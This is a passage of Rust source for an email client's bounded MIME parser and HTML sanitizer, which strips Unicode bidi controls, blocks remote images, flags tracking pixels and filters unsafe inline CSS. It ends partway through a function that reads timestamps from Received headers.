//! Resource-bounded RFC 5322 / MIME parser, Unicode BiDi sanitizer,
//! remote tracking pixel detector, and HTML-to-Safe-Document-AST converter.
//!
//! Security guarantees:
//! - Hard size caps on raw emails (`MAX_RAW_EMAIL_BYTES`), MIME parts (`MAX_MIME_PARTS`), and body text.
//! - Zero JavaScript, CSS execution, SVG scripts, `<form>`, `<iframe>`, or automatic remote fetches.
//! - Produces a strictly typed `SafeDocument` AST rendered natively by Flutter (no WebView required).

use mail_parser::{AddressList, HeaderValue, MessageParser};
use scraper::{ElementRef, Html, Node};
use serde::{Deserialize, Serialize};
use std::collections::{HashMap, HashSet};
use thiserror::Error;
use url::Url;

pub const MAX_RAW_EMAIL_BYTES: usize = 32 * 1024 * 1024; // 32 MiB
pub const MAX_MIME_PARTS: usize = 128;
pub const MAX_BODY_CHARS: usize = 512_000;
pub const MAX_AST_DEPTH: usize = 64;
pub const SAFE_AST_VERSION: u8 = 2;

#[derive(Debug, Error)]
pub enum MimeError {
    #[error("raw message exceeds maximum safe size limit ({size} > {limit} bytes)")]
    MessageTooLarge { size: usize, limit: usize },
    #[error("failed to parse RFC 5322 message")]
    ParseFailed,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct EmailAddress {
    pub display_name: String,
    pub address: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ExtractedAttachment {
    pub filename: String,
    pub declared_mime: String,
    pub content_id: Option<String>,
    pub is_inline: bool,
    pub bytes: Vec<u8>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct TrackerHit {
    pub url: String,
    pub reason: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ExtractedLink {
    pub visible_text: String,
    pub href: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum SafeBlock {
    Heading { level: u8, text: String },
    Paragraph { runs: Vec<SafeTextRun> },
    Quote { blocks: Vec<SafeBlock> },
    List { ordered: bool, items: Vec<String> },
    CodeBlock { text: String },
    ImageBlocked {
        alt: String,
        remote_url: String,
        is_tracker: bool,
        #[serde(default)]
        width: Option<u32>,
        #[serde(default)]
        height: Option<u32>,
        #[serde(default)]
        link_href: Option<String>,
    },
    InlineImage {
        content_id: String,
        alt: String,
        #[serde(default)]
        width: Option<u32>,
        #[serde(default)]
        height: Option<u32>,
        #[serde(default)]
        link_href: Option<String>,
    },
    Divider,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SafeTextRun {
    pub text: String,
    pub bold: bool,
    pub italic: bool,
    pub code: bool,
    pub link_href: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct SafeDocument {
    #[serde(default)]
    pub ast_version: u8,
    pub blocks: Vec<SafeBlock>,
    pub links: Vec<ExtractedLink>,
    pub blocked_remote_urls: Vec<String>,
    pub trackers: Vec<TrackerHit>,
    pub sanitized_html_fallback: Option<String>,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ParsedEmail {
    pub message_id: Option<String>,
    pub in_reply_to: Option<String>,
    pub references: Vec<String>,
    pub subject: String,
    pub from: Vec<EmailAddress>,
    pub reply_to: Vec<EmailAddress>,
    pub to: Vec<EmailAddress>,
    pub cc: Vec<EmailAddress>,
    pub return_path: Option<String>,
    pub date_unix: i64,
    pub has_date_header: bool,
    pub plain_text: String,
    pub snippet: String,
    pub safe_doc: SafeDocument,
    pub raw_headers: Vec<(String, String)>,
    pub attachments: Vec<ExtractedAttachment>,
    pub bidi_controls_stripped: usize,
    pub truncated_parts: bool,
}

fn normalize_message_id_token(raw: &str) -> Option<String> {
    let cleaned = raw
        .trim()
        .trim_matches(&['<', '>', ' ', '\t', '\r', '\n'][..])
        .to_ascii_lowercase();
    if cleaned.is_empty() {
        None
    } else {
        Some(cleaned)
    }
}

fn extract_header_message_ids(val: Option<mail_parser::TextList<'_>>) -> Vec<String> {
    let mut out = Vec::new();
    let Some(list) = val else {
        return out;
    };
    for t in list.iter() {
        for part in t.split_whitespace() {
            if let Some(tok) = normalize_message_id_token(part) {
                if !out.contains(&tok) {
                    out.push(tok);
                }
            }
        }
    }
    out
}

impl ParsedEmail {
    /// Compute a canonical RFC 5322 thread root key (`ref:<root-message-id>`).
    ///
    /// Order of precedence:
    /// 1. First entry in `References:` (canonical RFC 5322 §3.6.4 thread root)
    /// 2. `In-Reply-To:`
    /// 3. Own `Message-ID:` (seeds the thread root for future replies)
    pub fn compute_thread_key(&self) -> Option<String> {
        if let Some(root) = self.references.first() {
            return Some(format!("ref:{root}"));
        }
        if let Some(ref irt) = self.in_reply_to {
            return Some(format!("ref:{irt}"));
        }
        self.message_id
            .as_deref()
            .and_then(normalize_message_id_token)
            .map(|mid| format!("ref:{mid}"))
    }
}

/// Strip dangerous Unicode bidirectional override/isolate controls (Trojan Source / filename RLO spoofing).
pub fn sanitize_bidi(input: &str) -> (String, usize) {
    let mut out = String::with_capacity(input.len());
    let mut stripped = 0usize;
    for ch in input.chars() {
        if matches!(
            ch,
            '\u{202A}'..='\u{202E}' | '\u{2066}'..='\u{2069}' | '\u{200E}' | '\u{200F}' | '\u{061C}'
        ) {
            stripped += 1;
        } else {
            out.push(ch);
        }
    }
    (out, stripped)
}

/// Parse raw RFC 5322 bytes with strict resource bounds, producing plain text, Safe AST, headers, and attachments.
pub fn parse_email_bounded(raw: &[u8]) -> Result<ParsedEmail, MimeError> {
    if raw.len() > MAX_RAW_EMAIL_BYTES {
        return Err(MimeError::MessageTooLarge {
            size: raw.len(),
            limit: MAX_RAW_EMAIL_BYTES,
        });
    }

    let parser = MessageParser::default();
    let msg = parser.parse(raw).ok_or(MimeError::ParseFailed)?;

    let mut bidi_total = 0usize;
    let clean_str = |s: &str, count: &mut usize| -> String {
        let (c, n) = sanitize_bidi(s);
        *count += n;
        c
    };

    let subject = clean_str(msg.subject().unwrap_or("(No Subject)"), &mut bidi_total);
    let from = extract_addrs(msg.from(), &mut bidi_total);
    let reply_to = extract_addrs(msg.reply_to(), &mut bidi_total);
    let to = extract_addrs(msg.to(), &mut bidi_total);
    let cc = extract_addrs(msg.cc(), &mut bidi_total);
    let return_path = msg
        .return_path()
        .and_then(|tl| tl.first())
        .map(|s| clean_str(s, &mut bidi_total));
    let message_id = msg
        .message_id()
        .and_then(normalize_message_id_token);
    let in_reply_to = extract_header_message_ids(msg.in_reply_to())
        .into_iter()
        .next();
    let references = extract_header_message_ids(msg.references());
    let (date_unix, has_date_header) = if let Some(d) = msg.date() {
        (d.to_timestamp(), true)
    } else if let Some(recv_ts) = extract_received_timestamp(&msg) {
        (recv_ts, false)
    } else {
        // NEVER fall back to Utc::now() — dateless emails must not jump to the top of the Inbox!
        (0, false)
    };

    // Collect raw headers (important for SPF/DKIM/DMARC/ARC & Rspamd inspection)
    let mut raw_headers = Vec::new();
    for h in msg.headers() {
        let name = h.name().as_str().to_owned();
        let val = header_value_to_string(&h.value());
        if !val.is_empty() {
            raw_headers.push((name, val));
        }
    }

    // Plain-text body (bounded)
    let mut plain_raw = msg
        .body_text(0)
        .map(|c| c.into_owned())
        .unwrap_or_default();
    if plain_raw.chars().count() > MAX_BODY_CHARS {
        plain_raw = plain_raw.chars().take(MAX_BODY_CHARS).collect();
    }
    let plain_text = clean_str(&plain_raw, &mut bidi_total);

    // HTML body -> Safe Document AST + ultra-strict fallback HTML
    let safe_doc = if let Some(html_cow) = msg.body_html(0) {
        let html_bounded: String = if html_cow.chars().count() > MAX_BODY_CHARS {
            html_cow.chars().take(MAX_BODY_CHARS).collect()
        } else {
            html_cow.into_owned()
        };
        let (html_clean, n) = sanitize_bidi(&html_bounded);
        bidi_total += n;
        html_to_safe_document(&html_clean)
    } else {
        plain_text_to_safe_document(&plain_text)
    };

    // Derive final plain text fallback if email was HTML-only
    let final_plain = if plain_text.trim().is_empty() {
        safe_document_to_plain(&safe_doc)
    } else {
        plain_text
    };

    let snippet: String = final_plain
        .split_whitespace()
        .collect::<Vec<_>>()
        .join(" ")
        .chars()
        .take(180)
        .collect();

    // Extract attachments (bounded to MAX_MIME_PARTS)
    let mut attachments = Vec::new();
    let mut truncated_parts = false;
    for (idx, part) in msg.attachments().enumerate() {
        if idx >= MAX_MIME_PARTS {
            truncated_parts = true;
            break;
        }
        let raw_name = part
            .attachment_name()
            .unwrap_or("unnamed_attachment.bin");
        let filename = clean_str(raw_name, &mut bidi_total);
        let declared_mime = part
            .content_type()
            .map(|ct| {
                if let Some(sub) = ct.subtype() {
                    format!("{}/{}", ct.ctype(), sub)
                } else {
                    ct.ctype().to_owned()
                }
            })
            .unwrap_or_else(|| "application/octet-stream".into());
        let content_id = part.content_id().map(|s| s.to_owned());
        let is_inline = part
            .content_disposition()
            .map(|cd| cd.ctype().eq_ignore_ascii_case("inline"))
            .unwrap_or(false)
            || content_id.is_some();

        attachments.push(ExtractedAttachment {
            filename,
            declared_mime,
            content_id,
            is_inline,
            bytes: part.decoded().into_owned(),
        });
    }

    Ok(ParsedEmail {
        message_id,
        in_reply_to,
        references,
        subject,
        from,
        reply_to,
        to,
        cc,
        return_path,
        date_unix,
        has_date_header,
        plain_text: final_plain,
        snippet,
        safe_doc,
        raw_headers,
        attachments,
        bidi_controls_stripped: bidi_total,
        truncated_parts,
    })
}

fn extract_addrs(addr: Option<AddressList<'_>>, bidi_count: &mut usize) -> Vec<EmailAddress> {
    let mut out = Vec::new();
    let Some(a) = addr else { return out };
    for item in a.mailboxes() {
        let (name, n1) = sanitize_bidi(item.name().unwrap_or(""));
        let (email, n2) = sanitize_bidi(item.address().unwrap_or(""));
        *bidi_count += n1 + n2;
        if !email.is_empty() {
            out.push(EmailAddress {
                display_name: name,
                address: email,
            });
        }
    }
    out
}

fn header_value_to_string(val: &HeaderValue<'_>) -> String {
    match val {
        HeaderValue::Text(t) => (*t).to_owned(),
        HeaderValue::TextList(list) => list.iter().collect::<Vec<_>>().join(", "),
        HeaderValue::Address(addr) => addr
            .mailboxes()
            .filter_map(|a| a.address())
            .collect::<Vec<_>>()
            .join(", "),
        HeaderValue::DateTime(dt) => dt.to_rfc3339(),
        HeaderValue::ContentType(ct) => format!(
            "{}/{}",
            ct.ctype(),
            ct.subtype().unwrap_or("octet-stream")
        ),
        HeaderValue::Received(r) => format!("{r:?}"),
        HeaderValue::Empty => String::new(),
    }
}

/// Convert raw untrusted HTML into a strictly sanitized `SafeDocument` AST + tracker report.
pub fn html_to_safe_document(raw_html: &str) -> SafeDocument {
    // 1. Strict allowlist HTML sanitization via ammonia (strips <script>, <style>, <svg>, <form>, <iframe>, event handlers, javascript: URLs)
    let mut builder = ammonia::Builder::new();
    let allowed_tags: HashSet<&str> = [
        "p", "br", "div", "span", "h1", "h2", "h3", "h4", "h5", "h6",
        "strong", "b", "em", "i", "u", "code", "pre", "blockquote",
        "ul", "ol", "li", "a", "img", "hr",
        "table", "thead", "tbody", "tfoot", "tr", "th", "td",
        "section", "article", "header", "footer", "main", "center",
        "figure", "figcaption", "small", "sub", "sup", "font",
    ]
    .into_iter()
    .collect();
    let mut tag_attrs: HashMap<&str, HashSet<&str>> = HashMap::new();
    tag_attrs.insert("a", ["href", "title"].into_iter().collect());
    tag_attrs.insert("img", ["src", "alt", "width", "height"].into_iter().collect());

    let url_schemes: HashSet<&str> = ["http", "https", "mailto", "cid"].into_iter().collect();
    let cleaned_html = builder
        .tags(allowed_tags)
        .tag_attributes(tag_attrs)
        .url_schemes(url_schemes)
        .clean(raw_html)
        .to_string();

    // 2. Walk sanitized DOM to build native SafeBlock AST, extract links, and block/flag remote images & trackers
    let dom = Html::parse_fragment(&cleaned_html);
    let mut blocks = Vec::new();
    let mut links = Vec::new();
    let mut blocked_remote_urls = Vec::new();
    let mut trackers = Vec::new();

    walk_children_preserving_order(
        dom.root_element(),
        0,
        &mut blocks,
        &mut links,
        &mut blocked_remote_urls,
        &mut trackers,
    );

    // 3. Build ultra-locked HTML fallback with ALL remote image `src` replaced by safe empty placeholder
    let fallback_html = strip_remote_img_src(&cleaned_html);

    SafeDocument {
        ast_version: SAFE_AST_VERSION,
        blocks,
        links,
        blocked_remote_urls,
        trackers,
        sanitized_html_fallback: Some(fallback_html),
    }
}

fn is_block_tag(name: &str) -> bool {
    matches!(
        name,
        "p" | "div"
            | "table"
            | "thead"
            | "tbody"
            | "tfoot"
            | "tr"
            | "td"
            | "th"
            | "h1"
            | "h2"
            | "h3"
            | "h4"
            | "h5"
            | "h6"
            | "ul"
            | "ol"
            | "li"
            | "blockquote"
            | "pre"
            | "hr"
            | "section"
            | "article"
            | "header"
            | "footer"
            | "main"
            | "center"
            | "figure"
            | "figcaption"
    )
}

fn flush_runs(runs: &mut Vec<SafeTextRun>, blocks: &mut Vec<SafeBlock>) {
    if !runs.is_empty() {
        let taken = std::mem::take(runs);
        let has_visible = taken.iter().any(|r| !r.text.trim().is_empty());
        if has_visible {
            blocks.push(SafeBlock::Paragraph { runs: taken });
        }
    }
}

/// Walk children of a container while coalescing adjacent inline runs (`text`, `b`, `span`, `a`, `br`)
/// and ALWAYS flushing text BEFORE emitting any `<img>` or block child so document order is preserved 100%.
fn walk_children_preserving_order(
    parent: ElementRef<'_>,
    depth: usize,
    blocks: &mut Vec<SafeBlock>,
    links: &mut Vec<ExtractedLink>,
    blocked_remote: &mut Vec<String>,
    trackers: &mut Vec<TrackerHit>,
) {
    if depth > MAX_AST_DEPTH {
        return;
    }
    let mut pending_runs: Vec<SafeTextRun> = Vec::new();
    for child in parent.children() {
        match child.value() {
            Node::Text(t) => {
                let s = normalize_ws(&t.text);
                if !s.is_empty() {
                    pending_runs.push(SafeTextRun {
                        text: s,
                        bold: false,
                        italic: false,
                        code: false,
                        link_href: None,
                    });
                }
            }
            Node::Element(el) => {
                let name = el.name();
                if is_block_tag(name) || name == "img" {
                    flush_runs(&mut pending_runs, blocks);
                    walk_node(child, depth + 1, blocks, links, blocked_remote, trackers);
                } else {
                    collect_inline_node(
                        child,
                        depth + 1,
                        false,
                        false,
                        false,
                        None,
                        &mut pending_runs,
                        links,
                        blocks,
                        blocked_remote,
                        trackers,
                    );
                }
            }
            _ => {}
        }
    }
    flush_runs(&mut pending_runs, blocks);
}

fn walk_node(
    node: ego_tree::NodeRef<'_, Node>,
    depth: usize,
    blocks: &mut Vec<SafeBlock>,
    links: &mut Vec<ExtractedLink>,
    blocked_remote: &mut Vec<String>,
    trackers: &mut Vec<TrackerHit>,
) {
    if depth > MAX_AST_DEPTH {
        return;
    }
    match node.value() {
        Node::Text(t) => {
            let trimmed = normalize_ws(&t.text);
            if !trimmed.is_empty() {
                blocks.push(SafeBlock::Paragraph {
                    runs: vec![SafeTextRun {
                        text: trimmed,
                        bold: false,
                        italic: false,
                        code: false,
                        link_href: None,
                    }],
                });
            }
        }
        Node::Element(el) => {
            let Some(el_ref) = ElementRef::wrap(node) else {
                return;
            };
            match el.name() {
                "h1" | "h2" | "h3" | "h4" | "h5" | "h6" => {
                    let level = el.name()[1..].parse::<u8>().unwrap_or(2);
                    let text = collect_text(el_ref);
                    if !text.is_empty() {
                        blocks.push(SafeBlock::Heading { level, text });
                    }
                    // Also preserve any images or links nested inside a heading
                    for c in node.children() {
                        if let Some(child_el) = ElementRef::wrap(c) {
                            if child_el.value().name() == "img" {
                                handle_image_element(child_el, None, blocks, blocked_remote, trackers);
                            }
                        }
                    }
                    collect_links_from_el(el_ref, links);
                }
                "hr" => blocks.push(SafeBlock::Divider),
                "pre" => {
                    let text = el_ref.text().collect::<String>();
                    if !text.trim().is_empty() {
                        blocks.push(SafeBlock::CodeBlock { text });
                    }
                }
                "blockquote" => {
                    let mut inner = Vec::new();
                    walk_children_preserving_order(
                        el_ref,
                        depth + 1,
                        &mut inner,
                        links,
                        blocked_remote,
                        trackers,
                    );
                    if !inner.is_empty() {
                        blocks.push(SafeBlock::Quote { blocks: inner });
                    }
                }
                "ul" | "ol" => {
                    let ordered = el.name() == "ol";
                    let mut items = Vec::new();
                    let mut list_images = Vec::new();
                    for c in node.children() {
                        if let Some(li) = ElementRef::wrap(c) {
                            if li.value().name() == "li" {
                                let t = collect_text(li);
                                if !t.is_empty() {
                                    items.push(t);
                                }
                                collect_links_from_el(li, links);
                                // Preserve any images inside <li>
                                for desc in li.descendants() {
                                    if let Some(d_el) = ElementRef::wrap(desc) {
                                        if d_el.value().name() == "img" {
                                            handle_image_element(
                                                d_el,
                                                None,
                                                &mut list_images,
                                                blocked_remote,
                                                trackers,
                                            );
                                        }
                                    }
                                }
                            }
                        }
                    }
                    if !items.is_empty() {
                        blocks.push(SafeBlock::List { ordered, items });
                    }
                    blocks.extend(list_images);
                }
                "img" => {
                    handle_image_element(el_ref, None, blocks, blocked_remote, trackers);
                }
                "p" => {
                    let mut runs = Vec::new();
                    collect_inline_runs(
                        node,
                        depth + 1,
                        false,
                        false,
                        false,
                        None,
                        &mut runs,
                        links,
                        blocks,
                        blocked_remote,
                        trackers,
                    );
                    flush_runs(&mut runs, blocks);
                }
                "a" => {
                    let mut runs = Vec::new();
                    collect_inline_node(
                        node,
                        depth + 1,
                        false,
                        false,
                        false,
                        None,
                        &mut runs,
                        links,
                        blocks,
                        blocked_remote,
                        trackers,
                    );
                    flush_runs(&mut runs, blocks);
                }
                _ => {
                    // Containers (`table`, `tbody`, `tr`, `td`, `th`, `div`, `section`, `center`, etc.)
                    walk_children_preserving_order(
                        el_ref,
                        depth + 1,
                        blocks,
                        links,
                        blocked_remote,
                        trackers,
                    );
                }
            }
        }
        _ => {}
    }
}

#[allow(clippy::too_many_arguments)]
fn collect_inline_node(
    child: ego_tree::NodeRef<'_, Node>,
    depth: usize,
    bold: bool,
    italic: bool,
    code: bool,
    link_href: Option<&str>,
    runs: &mut Vec<SafeTextRun>,
    links: &mut Vec<ExtractedLink>,
    blocks: &mut Vec<SafeBlock>,
    blocked_remote: &mut Vec<String>,
    trackers: &mut Vec<TrackerHit>,
) {
    if depth > MAX_AST_DEPTH {
        return;
    }
    match child.value() {
        Node::Text(t) => {
            let s = normalize_ws(&t.text);
            if !s.is_empty() {
                runs.push(SafeTextRun {
                    text: s,
                    bold,
                    italic,
                    code,
                    link_href: link_href.map(|h| h.to_owned()),
                });
            }
        }
        Node::Element(el) => {
            let Some(el_ref) = ElementRef::wrap(child) else {
                return;
            };
            match el.name() {
                "strong" | "b" => collect_inline_runs(
                    child, depth + 1, true, italic, code, link_href, runs, links, blocks, blocked_remote, trackers,
                ),
                "em" | "i" => collect_inline_runs(
                    child, depth + 1, bold, true, code, link_href, runs, links, blocks, blocked_remote, trackers,
                ),
                "code" => collect_inline_runs(
                    child, depth + 1, bold, italic, true, link_href, runs, links, blocks, blocked_remote, trackers,
                ),
                "br" => runs.push(SafeTextRun {
                    text: "\n".into(),
                    bold: false,
                    italic: false,
                    code: false,
                    link_href: None,
                }),
                "a" => {
                    let href = el.attr("href").unwrap_or("").trim();
                    let vis = collect_text(el_ref);
                    if !href.is_empty() {
                        links.push(ExtractedLink {
                            visible_text: vis,
                            href: href.to_owned(),
                        });
                    }
                    collect_inline_runs(
                        child,
                        depth + 1,
                        bold,
                        italic,
                        code,
                        if href.is_empty() { link_href } else { Some(href) },
                        runs,
                        links,
                        blocks,
                        blocked_remote,
                        trackers,
                    );
                }
                "img" => {
                    // CRITICAL: Flush any text runs BEFORE this image so images stay in exact document order!
                    flush_runs(runs, blocks);
                    handle_image_element(el_ref, link_href, blocks, blocked_remote, trackers);
                }
                name if is_block_tag(name) => {
                    // Nested block inside an inline wrapper (e.g. <a><div><img></div></a>): flush and recurse cleanly!
                    flush_runs(runs, blocks);
                    if link_href.is_some() {
                        collect_inline_runs(
                            child, depth + 1, bold, italic, code, link_href, runs, links, blocks, blocked_remote, trackers,
                        );
                        flush_runs(runs, blocks);
                    } else {
                        walk_node(child, depth + 1, blocks, links, blocked_remote, trackers);
                    }
                }
                _ => collect_inline_runs(
                    child, depth + 1, bold, italic, code, link_href, runs, links, blocks, blocked_remote, trackers,
                ),
            }
        }
        _ => {}
    }
}

#[allow(clippy::too_many_arguments)]
fn collect_inline_runs(
    node: ego_tree::NodeRef<'_, Node>,
    depth: usize,
    bold: bool,
    italic: bool,
    code: bool,
    link_href: Option<&str>,
    runs: &mut Vec<SafeTextRun>,
    links: &mut Vec<ExtractedLink>,
    blocks: &mut Vec<SafeBlock>,
    blocked_remote: &mut Vec<String>,
    trackers: &mut Vec<TrackerHit>,
) {
    if depth > MAX_AST_DEPTH {
        return;
    }
    for child in node.children() {
        collect_inline_node(
            child,
            depth,
            bold,
            italic,
            code,
            link_href,
            runs,
            links,
            blocks,
            blocked_remote,
            trackers,
        );
    }
}

fn parse_html_dimension(raw: Option<&str>) -> Option<u32> {
    let s = raw?.trim().to_ascii_lowercase();
    let num_str = s.trim_end_matches("px").trim();
    if num_str.ends_with('%') || num_str.is_empty() {
        return None;
    }
    let val = num_str.parse::<f64>().ok()?;
    if !val.is_finite() || val < 1.0 || val > 4096.0 {
        return None;
    }
    Some(val.round() as u32)
}

fn clean_image_url(raw: &str) -> String {
    // Strip embedded control chars (e.g. quoted-printable soft line wraps) and decode accidental double `&amp;`
    let no_ctrl: String = raw
        .trim()
        .chars()
        .filter(|c| !c.is_control())
        .collect();
    no_ctrl.replace("&amp;", "&")
}

fn handle_image_element(
    el_ref: ElementRef<'_>,
    link_href: Option<&str>,
    blocks: &mut Vec<SafeBlock>,
    blocked_remote: &mut Vec<String>,
    trackers: &mut Vec<TrackerHit>,
) {
    let el = el_ref.value();
    let src = clean_image_url(el.attr("src").unwrap_or(""));
    let alt = el.attr("alt").unwrap_or("").trim().to_owned();
    let width = parse_html_dimension(el.attr("width"));
    let height = parse_html_dimension(el.attr("height"));
    let link = link_href
        .map(|s| s.trim())
        .filter(|s| !s.is_empty())
        .map(|s| s.to_owned());

    if src.is_empty() {
        return;
    }
    if let Some(cid) = src.strip_prefix("cid:").or_else(|| src.strip_prefix("CID:")) {
        blocks.push(SafeBlock::InlineImage {
            content_id: cid.trim().to_owned(),
            alt,
            width,
            height,
            link_href: link,
        });
        return;
    }
    if src.starts_with("http://") || src.starts_with("https://") {
        let tracker_reason = detect_tracking_pixel(&src, el.attr("width"), el.attr("height"));
        let is_tracker = tracker_reason.is_some();
        if let Some(reason) = tracker_reason {
            trackers.push(TrackerHit {
                url: src.clone(),
                reason,
            });
        }
        blocked_remote.push(src.clone());
        blocks.push(SafeBlock::ImageBlocked {
            alt,
            remote_url: src,
            is_tracker,
            width,
            height,
            link_href: link,
        });
    }
}

/// Detect 1x1 tracking pixels, known open-tracker domains, and beacon paths.
pub fn detect_tracking_pixel(
    url_str: &str,
    width_attr: Option<&str>,
    height_attr: Option<&str>,
) -> Option<String> {
    let is_one_by_one = |v: Option<&str>| -> bool {
        v.map(|s| matches!(s.trim().trim_end_matches("px"), "0" | "1"))
            .unwrap_or(false)
    };
    if is_one_by_one(width_attr) && is_one_by_one(height_attr) {
        return Some("1x1 hidden tracking pixel dimensions".into());
    }

    if let Ok(parsed) = Url::parse(url_str) {
        let host = parsed.host_str().unwrap_or("").to_ascii_lowercase();
        let path = parsed.path().to_ascii_lowercase();
        const TRACKER_DOMAINS: &[&str] = &[
            "doubleclick.net",
            "google-analytics.com",
            "mailchimp.com",
            "list-manage.com",
            "sendgrid.net",
            "mailgun.org",
            "hubspotemail.net",
            "hs-analytics.net",
            "klaviyo.com",
            "mandrillapp.com",
            "mailtrack.io",
            "yesware.com",
            "mixmax.com",
            "superhuman.com",
            "boomeranggmail.com",
            "t.sidekickopen",
            "open.convertkit",
        ];
        if TRACKER_DOMAINS.iter().any(|d| host.contains(d)) {
            return Some(format!("Known email tracking host ({host})"));
        }
        if path.contains("/track/open")
            || path.contains("/wf/open")
            || path.contains("/pixel")
            || path.ends_with("/o.gif")
            || path.ends_with("/open.gif")
            || path.ends_with("/1x1.gif")
        {
            return Some(format!("Tracking beacon URL path ({path})"));
        }
    }
    None
}

fn strip_remote_img_src(html: &str) -> String {
    let re = regex::Regex::new(r#"(?i)(<img\b[^>]*?)\bsrc\s*=\s*["']https?://[^"']*["']"#)
        .expect("valid regex");
    re.replace_all(html, "$1data-blocked-src=\"1\"").into_owned()
}

fn plain_text_to_safe_document(plain: &str) -> SafeDocument {
    let url_re = regex::Regex::new(r"https?://[^\s<>()\[\]]+").expect("valid url regex");
    let mut blocks = Vec::new();
    let mut links = Vec::new();

    for para in plain.split("\n\n") {
        let trimmed = para.trim();
        if trimmed.is_empty() {
            continue;
        }
        for m in url_re.find_iter(trimmed) {
            let href = m.as_str().trim_end_matches(&['.', ',', ';', ')', '!'][..]).to_owned();
            links.push(ExtractedLink {
                visible_text: href.clone(),
                href,
            });
        }
        blocks.push(SafeBlock::Paragraph {
            runs: vec![SafeTextRun {
                text: trimmed.to_owned(),
                bold: false,
                italic: false,
                code: false,
                link_href: None,
            }],
        });
    }

    SafeDocument {
        ast_version: SAFE_AST_VERSION,
        blocks,
        links,
        blocked_remote_urls: Vec::new(),
        trackers: Vec::new(),
        sanitized_html_fallback: None,
    }
}

fn safe_document_to_plain(doc: &SafeDocument) -> String {
    let mut out = Vec::new();
    for b in &doc.blocks {
        match b {
            SafeBlock::Heading { text, .. } => out.push(text.clone()),
            SafeBlock::Paragraph { runs } => {
                let line: String = runs.iter().map(|r| r.text.as_str()).collect();
                if !line.trim().is_empty() {
                    out.push(line);
                }
            }
            SafeBlock::Quote { blocks } => {
                for qb in blocks {
                    if let SafeBlock::Paragraph { runs } = qb {
                        let line: String = runs.iter().map(|r| r.text.as_str()).collect();
                        out.push(format!("> {line}"));
                    }
                }
            }
            SafeBlock::List { items, .. } => {
                for it in items {
                    out.push(format!("• {it}"));
                }
            }
            SafeBlock::CodeBlock { text } => out.push(text.clone()),
            SafeBlock::ImageBlocked { alt, is_tracker, .. } => {
                if !is_tracker && !alt.is_empty() {
                    out.push(format!("[Blocked Image: {alt}]"));
                }
            }
            SafeBlock::InlineImage { alt, .. } => {
                if !alt.is_empty() {
                    out.push(format!("[Image: {alt}]"));
                }
            }
            SafeBlock::Divider => out.push("---".into()),
        }
    }
    out.join("\n\n")
}

fn collect_text(el: ElementRef<'_>) -> String {
    normalize_ws(&el.text().collect::<String>())
}

fn collect_links_from_el(el: ElementRef<'_>, links: &mut Vec<ExtractedLink>) {
    if let Ok(sel) = scraper::Selector::parse("a[href]") {
        for a in el.select(&sel) {
            if let Some(href) = a.value().attr("href") {
                links.push(ExtractedLink {
                    visible_text: collect_text(a),
                    href: href.to_owned(),
                });
            }
        }
    }
}

fn normalize_ws(s: &str) -> String {
    s.split_whitespace().collect::<Vec<_>>().join(" ")
}

/// Sanitize rich HTML authored in MailMaster's composer before sending over SMTP.
/// Preserves semantic formatting, tables, lists, links, and safe inline CSS styles while
/// strictly stripping scripts, event handlers, forms, iframes, and `javascript:`/`data:` URLs.
pub fn sanitize_outgoing_html(raw_html: &str) -> String {
    let (bidi_clean, _) = sanitize_bidi(raw_html);
    let mut builder = ammonia::Builder::default();
    builder
        .tags(HashSet::from([
            "p", "br", "div", "span", "h1", "h2", "h3", "h4", "h5", "h6", "strong", "b", "em", "i",
            "u", "s", "del", "ins", "sub", "sup", "code", "pre", "blockquote", "ul", "ol", "li",
            "a", "hr", "table", "thead", "tbody", "tfoot", "tr", "th", "td", "img",
        ]))
        .generic_attributes(HashSet::from(["style"]))
        .tag_attributes(HashMap::from([
            ("a", HashSet::from(["href", "title"])),
            ("img", HashSet::from(["src", "alt", "width", "height"])),
            ("td", HashSet::from(["colspan", "rowspan", "align"])),
            ("th", HashSet::from(["colspan", "rowspan", "align"])),
            ("table", HashSet::from(["cellpadding", "cellspacing", "border"])),
        ]))
        .url_schemes(HashSet::from(["https", "http", "mailto", "cid"]))
        .attribute_filter(|element, attribute, value| {
            if element == "img" && attribute == "src" {
                let lower = value.trim().to_ascii_lowercase();
                // Outgoing composed HTML only embeds local CID inline images (never remote trackers or data: URIs)
                if lower.starts_with("cid:") {
                    return Some(value.trim().to_owned().into());
                }
                return None;
            }
            if attribute != "style" {
                return Some(value.into());
            }
            let filtered = filter_safe_inline_css(value);
            if filtered.is_empty() {
                None
            } else {
                Some(filtered.into())
            }
        });
    builder.clean(&bidi_clean).to_string()
}

fn filter_safe_inline_css(style: &str) -> String {
    const ALLOWED_PROPS: &[&str] = &[
        "color",
        "background-color",
        "font-size",
        "font-family",
        "font-weight",
        "font-style",
        "text-align",
        "text-decoration",
        "border",
        "border-collapse",
        "border-left",
        "border-top",
        "border-bottom",
        "border-radius",
        "padding",
        "padding-left",
        "margin",
        "margin-top",
        "line-height",
        "width",
        "max-width",
        "height",
        "display",
    ];
    let mut kept = Vec::new();
    for decl in style.split(';') {
        let Some((prop, val)) = decl.split_once(':') else {
            continue;
        };
        let p = prop.trim().to_ascii_lowercase();
        let v = val.trim();
        if v.is_empty() || !ALLOWED_PROPS.contains(&p.as_str()) {
            continue;
        }
        let v_lower = v.to_ascii_lowercase();
        if v_lower.contains("url(")
            || v_lower.contains("expression(")
            || v_lower.contains("javascript:")
            || v_lower.contains("@import")
            || v_lower.contains("behavior:")
        {
            continue;
        }
        kept.push(format!("{p}: {v}"));
    }
    kept.join("; ")
}

/// Generate a clean plain-text fallback from composed HTML for `multipart/alternative` emails.
pub fn html_to_plain_fallback(raw_html: &str) -> String {
    let doc = html_to_safe_document(raw_html);
    safe_document_to_plain(&doc)
}

fn extract_received_timestamp(msg: &mail_parser::Message<'_>) -> Option<i64> {
    for h in msg.headers() {
        if h.name().as_str().eq_ignore_ascii_case("Received") {
            if let HeaderValue::Received(r) = h.value() {
                if let Some(dt) = r.date() {
                    return Some(dt.to_timestamp());
                }
            }
            let val = header_value_to_string(&h.value());
